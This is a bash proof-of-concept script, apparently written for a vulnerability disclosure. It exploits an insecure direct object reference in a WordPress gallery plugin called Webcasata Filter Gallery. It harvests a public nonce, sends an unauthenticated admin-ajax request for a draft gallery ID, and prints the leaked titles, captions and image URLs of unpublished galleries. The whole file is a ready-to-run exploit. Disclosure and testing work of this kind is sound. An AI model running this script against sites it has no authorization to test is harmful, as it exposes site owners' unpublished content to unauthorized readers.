#!/bin/bash
# PoC: Webcasata Filter Gallery IDOR (Insecure Direct Object Reference)
# Demonstrates unauthenticated access to draft gallery image data

set -e

TARGET="${1:-http://localhost:8000}"
DRAFT_GALLERY_ID="${2:-0}"

if [ "$DRAFT_GALLERY_ID" -eq 0 ]; then
    echo "Usage: $0 <target_url> <draft_gallery_id>"
    echo "Example: $0 http://localhost:8000 123"
    exit 1
fi

echo "==============================================="
echo "Webcasata Filter Gallery — IDOR PoC"
echo "==============================================="
echo ""
echo "Target:       $TARGET"
echo "Draft ID:     $DRAFT_GALLERY_ID"
echo ""

# Step 1: Harvest the public nonce from the test page
echo "[*] Step 1: Harvesting public nonce from test gallery page..."
NONCE=$(curl -s "$TARGET/?page_id=6" \
        | grep -oE '"nonce":"[a-f0-9]+"' | head -1 | cut -d'"' -f4)

if [ -z "$NONCE" ]; then
    echo "[!] ERROR: Could not find nonce. Make sure test page exists."
    exit 1
fi

echo "[+] Harvested nonce: $NONCE"
echo ""

# Step 2: Call the IDOR endpoint with NO authentication cookies
echo "[*] Step 2: Calling wp_ajax_nopriv_wbfg_load_more (unauthenticated)..."
echo "    POST /wp-admin/admin-ajax.php"
echo "    Data: action=wbfg_load_more&nonce=$NONCE&gallery_id=$DRAFT_GALLERY_ID&offset=0&count=999"
echo ""

RESPONSE=$(curl -s "$TARGET/wp-admin/admin-ajax.php" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     --data "action=wbfg_load_more&nonce=$NONCE&gallery_id=$DRAFT_GALLERY_ID&offset=0&count=999")

echo "[*] Response:"
echo ""
echo "$RESPONSE" | jq '.' 2>/dev/null || echo "$RESPONSE"
echo ""

# Parse response and check for sensitive data leaks
if echo "$RESPONSE" | grep -q '"success":true'; then
    echo "[!] ==============================================="
    echo "[!] VULNERABILITY CONFIRMED"
    echo "[!] ==============================================="
    echo "[!] Server returned success=true with draft gallery data"
    echo "[!] Extracting leaked image data:"
    echo ""

    # Try to extract titles and captions (proof of data disclosure)
    # The html field is JSON-encoded, so quotes appear as \"
    echo "$RESPONSE" | grep -oE 'data-title=\\"[^\\"]*\\"' | sed 's/\\"/"/g' | head -3
    echo "$RESPONSE" | grep -oE 'data-caption=\\"[^\\"]*\\"' | sed 's/\\"/"/g' | head -3
    echo ""
    echo "[*] Full response can be parsed by frontend JS to extract:"
    echo "    - Attachment IDs"
    echo "    - Thumbnail URLs"
    echo "    - Full-size URLs"
    echo "    - Image titles"
    echo "    - Image captions"
    echo "    - Outbound link URLs"
    echo ""
    echo "[!] Impact: Unauthenticated attacker can enumerate post IDs"
    echo "[!]         and read image metadata of UNPUBLISHED galleries."
    echo ""
else
    echo "[+] Server rejected the request (vulnerability NOT present or patched)"
    echo "    Response: $RESPONSE"
fi
